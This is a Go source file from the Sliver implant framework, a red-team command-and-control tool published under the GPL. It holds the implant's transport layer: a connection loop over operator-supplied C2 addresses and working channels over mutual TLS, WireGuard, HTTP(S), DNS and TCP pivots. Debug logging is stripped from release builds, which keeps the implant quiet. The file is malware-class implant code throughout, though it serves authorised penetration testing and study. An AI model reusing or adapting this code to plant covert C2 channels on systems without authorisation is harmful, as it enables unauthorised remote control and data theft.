package transports

/*
	Sliver Implant Framework
	Copyright (C) 2021  Bishop Fox

	This program is free software: you can redistribute it and/or modify
	it under the terms of the GNU General Public License as published by
	the Free Software Foundation, either version 3 of the License, or
	(at your option) any later version.

	This program is distributed in the hope that it will be useful,
	but WITHOUT ANY WARRANTY; without even the implied warranty of
	MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
	GNU General Public License for more details.

	You should have received a copy of the GNU General Public License
	along with this program.  If not, see <https://www.gnu.org/licenses/>.
*/

import (
	// {{if or .Config.IncludeWG .Config.IncludeHTTP}}
	"net"

	// {{end}}

	// {{if or .Config.IncludeMTLS .Config.IncludeWG}}
	"errors"
	"strconv"

	// {{end}}

	// {{if .Config.Debug}}
	"log"
	// {{end}}

	// {{if .Config.IncludeMTLS}}
	"crypto/tls"

	"github.com/bishopfox/sliver/implant/sliver/source/transports/mtls"

	// {{end}}

	// {{if or .Config.IncludeMTLS .Config.IncludeWG}}
	"github.com/hashicorp/yamux"

	// {{end}}

	// {{if .Config.IncludeWG}}
	"github.com/bishopfox/sliver/implant/sliver/source/transports/wireguard"
	"golang.zx2c4.com/wireguard/device"

	// {{end}}

	// {{if .Config.IncludeHTTP}}
	"github.com/bishopfox/sliver/implant/sliver/source/transports/httpclient"
	// {{end}}

	// {{if .Config.IncludeDNS}}
	"github.com/bishopfox/sliver/implant/sliver/source/transports/dnsclient"
	// {{end}}

	// {{if .Config.IncludeTCP}}
	"github.com/bishopfox/sliver/implant/sliver/source/transports/pivotclients"
	"google.golang.org/protobuf/proto"

	// {{end}}

	// {{if or .Config.IncludeMTLS .Config.IncludeWG .Config.IncludeHTTP .Config.IncludeDNS .Config.IncludeTCP}}
	"net/url"
	"sync"
	// {{end}}
	pb "github.com/bishopfox/sliver/protobuf/sliverpb"

	"io"
	"time"
)

var (
	_ time.Duration // Force import
	_ io.ReadCloser // Force import
)

type Start func() error
type Stop func() error

// nextSendEnvelope waits for the next usable transport envelope or the owning
// connection to end. Producer channels intentionally remain open across
// cleanup, so transport senders must use the connection lifecycle instead of
// ranging over Send.
func nextSendEnvelope(connection *Connection, send <-chan *pb.Envelope) (*pb.Envelope, bool) {
	if connection == nil {
		return nil, false
	}
	for {
		select {
		case <-connection.Done():
			return nil, false
		default:
		}
		select {
		case envelope, ok := <-send:
			if !ok {
				return nil, false
			}
			select {
			case <-connection.Done():
				return nil, false
			default:
			}
			if envelope == nil {
				continue
			}
			return envelope, true
		case <-connection.Done():
			return nil, false
		}
	}
}

// StartConnectionLoop - Starts the main connection loop
func StartConnectionLoop(abort <-chan struct{}, temporaryC2 ...string) <-chan *Connection {

	// {{if .Config.Debug}}
	log.Printf("Starting interactive session connection loop ...")
	// {{end}}

	nextConnection := make(chan *Connection)
	innerAbort := make(chan struct{})
	c2Generator := C2Generator(innerAbort, temporaryC2...)

	go func() {
		var connection *Connection
		defer close(nextConnection)
		defer func() {
			innerAbort <- struct{}{}
		}()
		for uri := range c2Generator {
			var err error

			// {{if .Config.Debug}}
			log.Printf("Next CC = %s", uri.String())
			// {{end}}

			switch uri.Scheme {

			// *** MTLS ***
			// {{if .Config.IncludeMTLS}}
			case "mtls":
				connection, err = mtlsConnect(uri)
				if err != nil {
					// {{if .Config.Debug}}
					log.Printf("[mtls] Connection failed %s", err)
					// {{end}}
					continue
				}
				// {{end}}  - IncludeMTLS
			case "wg":
				// *** WG ***
				// {{if .Config.IncludeWG}}
				connection, err = wgConnect(uri)
				if err != nil {
					// {{if .Config.Debug}}
					log.Printf("[wg] Connection failed %s", err)
					// {{end}}
					continue
				}
				// {{end}}  - IncludeWG
			case "https":
				fallthrough
			case "http":
				// *** HTTP ***
				// {{if .Config.IncludeHTTP}}
				connection, err = httpConnect(uri)
				if err != nil {
					// {{if .Config.Debug}}
					log.Printf("[%s] Connection failed %s", uri.Scheme, err)
					// {{end}}
					continue
				}
				// {{end}} - IncludeHTTP

			case "dns":
				// *** DNS ***
				// {{if .Config.IncludeDNS}}
				connection, err = dnsConnect(uri)
				if err != nil {
					// {{if .Config.Debug}}
					log.Printf("[dns] Connection failed %s", err)
					// {{end}}
					continue
				}
				// {{end}} - IncludeDNS

			case "namedpipe":
				// *** Named Pipe ***
				// {{if .Config.IncludeNamePipe}}
				connection, err = namedPipeConnect(uri)
				if err != nil {
					// {{if .Config.Debug}}
					log.Printf("[namedpipe] Connection failed %s", err)
					// {{end}}
					continue
				}
				// {{end}} -IncludeNamePipe

			case "tcppivot":
				// {{if .Config.IncludeTCP}}
				connection, err = tcpPivotConnect(uri)
				if err != nil {
					// {{if .Config.Debug}}
					log.Printf("[tcppivot] Connection failed %s", err)
					// {{end}}
					continue
				}
				// {{end}} -IncludeTCP

			default:
				// {{if .Config.Debug}}
				log.Printf("Unknown c2 protocol %s", uri.Scheme)
				// {{end}}
			}

			select {
			case nextConnection <- connection:
			case <-abort:
				return
			}
		}
	}()
	return nextConnection
}

// {{if .Config.IncludeMTLS}}
func mtlsConnect(uri *url.URL) (*Connection, error) {

	send := make(chan *pb.Envelope)
	recv := make(chan *pb.Envelope)
	ctrl := make(chan struct{})
	done := make(chan struct{})
	var conn *tls.Conn
	var muxSession *yamux.Session

	connection := &Connection{
		Send:    send,
		Recv:    recv,
		ctrl:    ctrl,
		tunnels: map[uint64]*Tunnel{},
		mutex:   &sync.RWMutex{},
		IsOpen:  false,
		uri:     uri,

		// Do not call directly, use exported Cleanup() instead
		cleanup: func() {
			// {{if .Config.Debug}}
			log.Printf("[mtls] lost connection, cleanup...")
			// {{end}}
			close(done)
			if muxSession != nil {
				muxSession.Close()
			}
			if conn != nil {
				conn.Close()
			}
		},
	}

	connection.Stop = func() error {
		// {{if .Config.Debug}}
		log.Printf("[mtls] Stop()")
		// {{end}}
		connection.Cleanup()
		return nil
	}

	connection.Start = func() error {
		// {{if .Config.Debug}}
		log.Printf("Connecting -> %s", uri.Host)
		// {{end}}
		lport, err := strconv.Atoi(uri.Port())
		if err != nil {
			// {{if .Config.Debug}}
			log.Printf("Error parsing mtls listen port %s (default to 8888)", err)
			// {{end}}
			lport = 8888
		}
		conn, err = mtls.Connect(uri.Hostname(), uint16(lport))
		if err != nil {
			return err
		}
		if conn == nil {
			errMsg := ""
			// {{if .Config.Debug}}
			errMsg = "mtls connection returned nil conn"
			// {{end}}
			return errors.New(errMsg)
		}
		if _, err := conn.Write([]byte(mtls.YamuxPreface)); err != nil {
			conn.Close()
			return err
		}
		cfg := yamux.DefaultConfig()
		// {{if .Config.Debug}}
		cfg.Logger = log.Default()
		cfg.LogOutput = nil
		// {{else}}
		cfg.Logger = nil
		cfg.LogOutput = io.Discard
		// {{end}}
		muxSession, err = yamux.Client(conn, cfg)
		if err != nil {
			conn.Close()
			return err
		}
		if muxSession == nil {
			conn.Close()
			errMsg := ""
			// {{if .Config.Debug}}
			errMsg = "[mtls] failed to create yamux session (nil)"
			// {{end}}
			return errors.New(errMsg)
		}
		connection.IsOpen = true

		go func() {
			defer connection.Cleanup()
			sendSem := make(chan struct{}, 64)
			ticker := time.NewTicker(mtls.PingInterval)
			defer ticker.Stop()

			sendEnvelope := func(envelope *pb.Envelope) {
				if envelope == nil {
					return
				}
				select {
				case sendSem <- struct{}{}:
				case <-done:
					return
				}
				go func(envelope *pb.Envelope) {
					defer func() {
						<-sendSem
					}()
					stream, err := muxSession.Open()
					if err != nil {
						connection.Cleanup()
						return
					}
					if isNilInterface(stream) {
						connection.Cleanup()
						return
					}
					defer stream.Close()
					if err := mtls.WriteEnvelope(stream, envelope); err != nil {
						connection.Cleanup()
						return
					}
				}(envelope)
			}

			sendPing := func() {
				select {
				case sendSem <- struct{}{}:
				case <-done:
					return
				}
				go func() {
					defer func() {
						<-sendSem
					}()
					stream, err := muxSession.Open()
					if err != nil {
						connection.Cleanup()
						return
					}
					if isNilInterface(stream) {
						connection.Cleanup()
						return
					}
					defer stream.Close()
					if err := mtls.WritePing(stream); err != nil {
						connection.Cleanup()
						return
					}
				}()
			}

			for {
				select {
				case envelope, ok := <-send:
					if !ok {
						return
					}
					sendEnvelope(envelope)
				case <-ticker.C:
					sendPing()
				case <-done:
					return
				}
			}
		}()

		go func() {
			defer connection.Cleanup()
			streamSem := make(chan struct{}, 128)
			for {
				stream, err := muxSession.Accept()
				if err != nil {
					return
				}
				if isNilInterface(stream) {
					return
				}

				select {
				case streamSem <- struct{}{}:
				case <-done:
					stream.Close()
					return
				}

				go func() {
					defer func() {
						<-streamSem
					}()
					defer stream.Close()
					envelope, err := mtls.ReadEnvelope(stream)
					if err != nil {
						return
					}
					if envelope != nil {
						select {
						case recv <- envelope:
						case <-done:
						}
					}
				}()
			}
		}()

		return nil
	}

	return connection, nil
}

// {{end}} -IncludeMTLS

// {{if .Config.IncludeWG}}
func wgConnect(uri *url.URL) (*Connection, error) {

	send := make(chan *pb.Envelope)
	recv := make(chan *pb.Envelope)
	ctrl := make(chan struct{})
	done := make(chan struct{})

	var conn net.Conn
	var dev *device.Device
	var muxSession *yamux.Session
	closeTransport := func() {
		if muxSession != nil {
			_ = muxSession.Close()
		}
		if conn != nil {
			_ = conn.Close()
		}
		if dev != nil {
			dev.Close()
		}
	}
	connection := &Connection{
		Send:    send,
		Recv:    recv,
		ctrl:    ctrl,
		tunnels: map[uint64]*Tunnel{},
		mutex:   &sync.RWMutex{},
		uri:     uri,
		IsOpen:  false,
		cleanup: func() {
			// {{if .Config.Debug}}
			log.Printf("[wg] lost connection, cleanup...")
			// {{end}}
			close(done)
			closeTransport()
		},
	}

	connection.Stop = func() error {
		// {{if .Config.Debug}}
		log.Printf("[wg] Stop()")
		// {{end}}
		connection.Cleanup()
		return nil
	}

	connection.Start = func() error {
		// {{if .Config.Debug}}
		log.Printf("Connecting -> %s", uri.Host)
		// {{end}}
		lport, err := strconv.Atoi(uri.Port())
		if err != nil {
			// {{if .Config.Debug}}
			log.Printf("Error parsing wg listen port %s (default to 53)", err)
			// {{end}}
			lport = 53
		}
		// Attempt to resolve the hostname in case
		// we received a domain name and not an IP address.
		// net.LookupHost() will still work with an IP address
		addrs, err := net.LookupHost(uri.Hostname())
		if err != nil {
			return err
		}
		if len(addrs) == 0 {
			return errors.New("{{if .Config.Debug}}Invalid address{{end}}")
		}
		hostname := addrs[0]
		conn, dev, err = wireguard.WGConnect(hostname, uint16(lport))
		if err != nil {
			return err
		}
		if _, err := conn.Write([]byte(wireguard.YamuxPreface)); err != nil {
			closeTransport()
			return err
		}
		cfg := yamux.DefaultConfig()
		// {{if .Config.Debug}}
		cfg.Logger = log.Default()
		cfg.LogOutput = nil
		// {{else}}
		cfg.Logger = nil
		cfg.LogOutput = io.Discard
		// {{end}}
		muxSession, err = yamux.Client(conn, cfg)
		if err != nil {
			closeTransport()
			return err
		}
		connection.IsOpen = true

		go func() {
			defer connection.Cleanup()
			sendSem := make(chan struct{}, 64)
			ticker := time.NewTicker(wireguard.PingInterval)
			defer ticker.Stop()

			sendEnvelope := func(envelope *pb.Envelope) {
				if envelope == nil {
					return
				}
				select {
				case sendSem <- struct{}{}:
				case <-done:
					return
				}
				go func(envelope *pb.Envelope) {
					defer func() {
						<-sendSem
					}()
					stream, err := muxSession.Open()
					if err != nil {
						connection.Cleanup()
						return
					}
					defer stream.Close()
					if err := wireguard.WriteEnvelope(stream, envelope); err != nil {
						connection.Cleanup()
						return
					}
				}(envelope)
			}

			sendPing := func() {
				select {
				case sendSem <- struct{}{}:
				case <-done:
					return
				}
				go func() {
					defer func() {
						<-sendSem
					}()
					stream, err := muxSession.Open()
					if err != nil {
						connection.Cleanup()
						return
					}
					defer stream.Close()
					if err := wireguard.WritePing(stream); err != nil {
						connection.Cleanup()
						return
					}
				}()
			}

			for {
				select {
				case envelope, ok := <-send:
					if !ok {
						return
					}
					sendEnvelope(envelope)
				case <-ticker.C:
					sendPing()
				case <-done:
					return
				}
			}
		}()

		go func() {
			defer connection.Cleanup()
			streamSem := make(chan struct{}, 128)
			for {
				stream, err := muxSession.Accept()
				if err != nil {
					return
				}

				select {
				case streamSem <- struct{}{}:
				case <-done:
					stream.Close()
					return
				}

				go func() {
					defer func() {
						<-streamSem
					}()
					defer stream.Close()
					envelope, err := wireguard.ReadEnvelope(stream)
					if err != nil {
						return
					}
					if envelope != nil {
						select {
						case recv <- envelope:
						case <-done:
						}
					}
				}()
			}
		}()

		return nil
	}

	return connection, nil
}

// {{end}} -IncludeWG

// {{if .Config.IncludeHTTP}}
const httpEnvelopeWriteWindow = 64

type httpEnvelopeWriter interface {
	WriteEnvelope(*pb.Envelope) error
}

// sendHTTPEnvelopes permits concurrent POSTs without allowing one stalled
// request to be overtaken by an unbounded number of later envelopes. A slot is
// retired in source order: request base+window cannot launch until base has
// completed. The server acknowledges a POST only after synchronous dispatch,
// so this also bounds handler-level reordering.
func sendHTTPEnvelopes(connection *Connection, send <-chan *pb.Envelope, writer httpEnvelopeWriter, window int) {
	if connection == nil || writer == nil {
		return
	}
	if window <= 0 {
		window = 1
	}
	retirements := make([]<-chan struct{}, 0, window)
	for {
		if len(retirements) == window {
			select {
			case <-connection.Done():
				return
			case <-retirements[0]:
				retirements = retirements[1:]
			}
		}

		envelope, ok := nextSendEnvelope(connection, send)
		if !ok {
			return
		}
		// {{if .Config.Debug}}
		log.Printf("[http] send envelope ...")
		// {{end}}
		retired := make(chan struct{})
		retirements = append(retirements, retired)
		go func(envelope *pb.Envelope, retired chan<- struct{}) {
			defer close(retired)
			if err := writer.WriteEnvelope(envelope); err != nil {
				connection.Cleanup()
			}
		}(envelope, retired)
	}
}

func httpConnect(uri *url.URL) (*Connection, error) {
	send := make(chan *pb.Envelope)
	recv := make(chan *pb.Envelope)
	ctrl := make(chan struct{}, 1)
	connection := &Connection{
		Send:    send,
		Recv:    recv,
		ctrl:    ctrl,
		tunnels: map[uint64]*Tunnel{},
		mutex:   &sync.RWMutex{},
		uri:     uri,
		IsOpen:  false,
		cleanup: func() {
			// {{if .Config.Debug}}
			log.Printf("[http] lost connection, cleanup...")
			// {{end}}
			ctrl <- struct{}{}
		},
	}

	connection.Stop = func() error {
		// {{if .Config.Debug}}
		log.Printf("[http] Stop()")
		// {{end}}
		connection.Cleanup()
		return nil
	}

	connection.Start = func() error {
		// {{if .Config.Debug}}
		log.Printf("Connecting -> http(s)://%s", uri.Host)
		// {{end}}
		opts := httpclient.ParseHTTPOptions(uri)
		client, err := httpclient.HTTPStartSession(uri.Host, uri.Path, opts)
		if err != nil {
			// {{if .Config.Debug}}
			log.Printf("http(s) connection error %v", err)
			// {{end}}
			return err
		}
		connection.IsOpen = true
		connection.proxyURL, _ = url.Parse(client.ProxyURL)

		go func() {
			defer connection.Cleanup()
			sendHTTPEnvelopes(connection, send, client, httpEnvelopeWriteWindow)
		}()

		go func() {
			defer connection.Cleanup()
			errCount := 0 // Number of sequential errors
			for {
				select {
				case <-ctrl:
					return
				default:
					envelope, err := client.ReadEnvelope()
					if err == io.EOF {
						// {{if .Config.Debug}}
						log.Printf("[http] eof")
						// {{end}}
						return
					}
					switch errType := err.(type) {
					case nil:
						errCount = 0
						if envelope != nil {
							select {
							case recv <- envelope:
							case <-connection.Done():
								return
							}
						}
					case *url.Error:
						errCount++
						if err, ok := errType.Err.(net.Error); ok && err.Timeout() {
							// {{if .Config.Debug}}
							log.Printf("timeout error #%d", errCount)
							// {{end}}
							if errCount < opts.MaxErrors {
								continue
							}
						}
						return
					case net.Error:
						errCount++
						if errType.Timeout() {
							// {{if .Config.Debug}}
							log.Printf("timeout error #%d", errCount)
							// {{end}}
							if errCount < opts.MaxErrors {
								continue
							}
						}
						return
					default:
						errCount++
						// {{if .Config.Debug}}
						log.Printf("[http] error: %#v", err)
						// {{end}}
						if errCount < opts.MaxErrors {
							continue
						}
						return // Max errors exceeded
					}
				}
			}
		}()

		return nil
	}

	return connection, nil
}

// {{end}} -IncludeHTTP

// {{if .Config.IncludeDNS}}
func dnsConnect(uri *url.URL) (*Connection, error) {
	send := make(chan *pb.Envelope)
	recv := make(chan *pb.Envelope)
	ctrl := make(chan struct{}, 1)
	connection := &Connection{
		Send:    send,
		Recv:    recv,
		ctrl:    ctrl,
		tunnels: map[uint64]*Tunnel{},
		mutex:   &sync.RWMutex{},
		IsOpen:  true,
		cleanup: func() {
			// {{if .Config.Debug}}
			log.Printf("[dns] lost connection, cleanup...")
			// {{end}}
			ctrl <- struct{}{} // Stop polling
		},
	}

	connection.Stop = func() error {
		// {{if .Config.Debug}}
		log.Printf("[dns] Stop()")
		// {{end}}
		connection.Cleanup()
		return nil
	}

	connection.Start = func() error {
		dnsParent := uri.Hostname()
		// {{if .Config.Debug}}
		log.Printf("Attempting to connect via DNS via parent: %s\n", dnsParent)
		// {{end}}
		opts := dnsclient.ParseDNSOptions(uri)
		client, err := dnsclient.DNSStartSession(dnsParent, opts)
		if err != nil {
			return err
		}
		// {{if .Config.Debug}}
		log.Printf("Starting new session with id = %v\n", client)
		// {{end}}

		go func() {
			defer connection.Cleanup()
			for {
				envelope, ok := nextSendEnvelope(connection, send)
				if !ok {
					return
				}
				if err := client.WriteEnvelope(envelope); err != nil {
					return
				}
			}
		}()

		go func() {
			errCount := 0 // Number of sequential errors
			defer connection.Cleanup()
			for {
				select {
				case <-ctrl:
					return
				default:
					envelope, err := client.ReadEnvelope()
					switch err {
					case nil:
						errCount = 0
						if envelope != nil {
							select {
							case recv <- envelope:
							case <-connection.Done():
								return
							}
						}
						time.Sleep(time.Millisecond * 250)
					case dnsclient.ErrTimeout:
						errCount++
						// {{if .Config.Debug}}
						log.Printf("[dns] timeout")
						// {{end}}
						if errCount < opts.MaxErrors {
							continue
						}
					case dnsclient.ErrClosed:
						// {{if .Config.Debug}}
						log.Printf("[dns] session is closed")
						// {{end}}
						return
					case io.EOF:
						// {{if .Config.Debug}}
						log.Printf("[dns] eof")
						// {{end}}
						return
					default:
						errCount++
						// {{if .Config.Debug}}
						log.Printf("[dns] error: %s", err)
						// {{end}}
						if errCount < opts.MaxErrors {
							continue
						}
						return
					}
				}
			}
		}()

		return nil
	}

	return connection, nil
}

// {{end}} - .IncludeDNS

// {{if .Config.IncludeTCP}}
func tcpPivotConnect(uri *url.URL) (*Connection, error) {

	send := make(chan *pb.Envelope)
	recv := make(chan *pb.Envelope)
	ctrl := make(chan struct{}, 1)
	pingCtrl := make(chan struct{}, 1)
	connection := &Connection{
		Send:    send,
		Recv:    recv,
		ctrl:    ctrl,
		tunnels: map[uint64]*Tunnel{},
		mutex:   &sync.RWMutex{},
		IsOpen:  true,
		cleanup: func() {
			// {{if .Config.Debug}}
			log.Printf("[tcp pivot] lost connection, cleanup...")
			// {{end}}
			pingCtrl <- struct{}{}
			ctrl <- struct{}{}
		},
	}

	connection.Stop = func() error {
		// {{if .Config.Debug}}
		log.Printf("[tcp pivot] Stop()")
		// {{end}}
		connection.Cleanup()
		return nil
	}

	connection.Start = func() error {
		// {{if .Config.Debug}}
		log.Printf("Attempting to connect via TCP Pivot to %s:%s\n",
			uri.Hostname(), uri.Port(),
		)
		// {{end}}

		opts := pivotclients.ParseTCPPivotOptions(uri)
		pivot, err := pivotclients.TCPPivotStartSession(uri.Host, opts)
		if err != nil {
			return err
		}

		go func() {
			for {
				select {
				case <-pingCtrl:
					return
				case <-time.After(time.Minute):
					// {{if .Config.Debug}}
					log.Printf("[tcp pivot] peer ping...")
					// {{end}}
					data, _ := proto.Marshal(&pb.PivotPing{
						Nonce: uint32(time.Now().UnixNano()),
					})
					if !connection.SendEnvelope(&pb.Envelope{
						Type: pb.MsgPivotPeerPing,
						Data: data,
					}) {
						return
					}
					// {{if .Config.Debug}}
					log.Printf("[tcp pivot] server ping...")
					// {{end}}
					data, _ = proto.Marshal(&pb.PivotPing{
						Nonce: uint32(time.Now().UnixNano()),
					})
					if !connection.SendEnvelope(&pb.Envelope{
						Type: pb.MsgPivotServerPing,
						Data: data,
					}) {
						return
					}
				}
			}
		}()

		go func() {
			defer func() {
				connection.Cleanup()
			}()
			for {
				envelope, ok := nextSendEnvelope(connection, send)
				if !ok {
					return
				}
				// {{if .Config.Debug}}
				log.Printf("[tcp pivot] send loop envelope type %d\n", envelope.Type)
				// {{end}}
				if err := pivot.WriteEnvelope(envelope); err != nil {
					return
				}
			}
		}()

		go func() {
			defer connection.Cleanup()
			for {
				envelope, err := pivot.ReadEnvelope()
				if err == io.EOF {
					// {{if .Config.Debug}}
					log.Printf("[tcp pivot] eof")
					// {{end}}
					return
				}
				if err != nil {
					// {{if .Config.Debug}}
					log.Printf("[tcp pivot] read envelope error: %s", err)
					// {{end}}
					continue
				}
				if envelope == nil {
					// {{if .Config.Debug}}
					log.Printf("[tcp pivot] read nil envelope")
					// {{end}}
					continue
				}
				if envelope.Type == pb.MsgPivotPeerPing {
					// {{if .Config.Debug}}
					log.Printf("[tcp pivot] received peer pong")
					// {{end}}
					continue
				}
				if err == nil {
					select {
					case recv <- envelope:
					case <-connection.Done():
						return
					}
					// {{if .Config.Debug}}
					log.Printf("[tcp pivot] Receive loop envelope type %d\n", envelope.Type)
					// {{end}}
				}
			}
		}()

		return nil
	}

	return connection, nil
}

// {{end}} -IncludeTCP
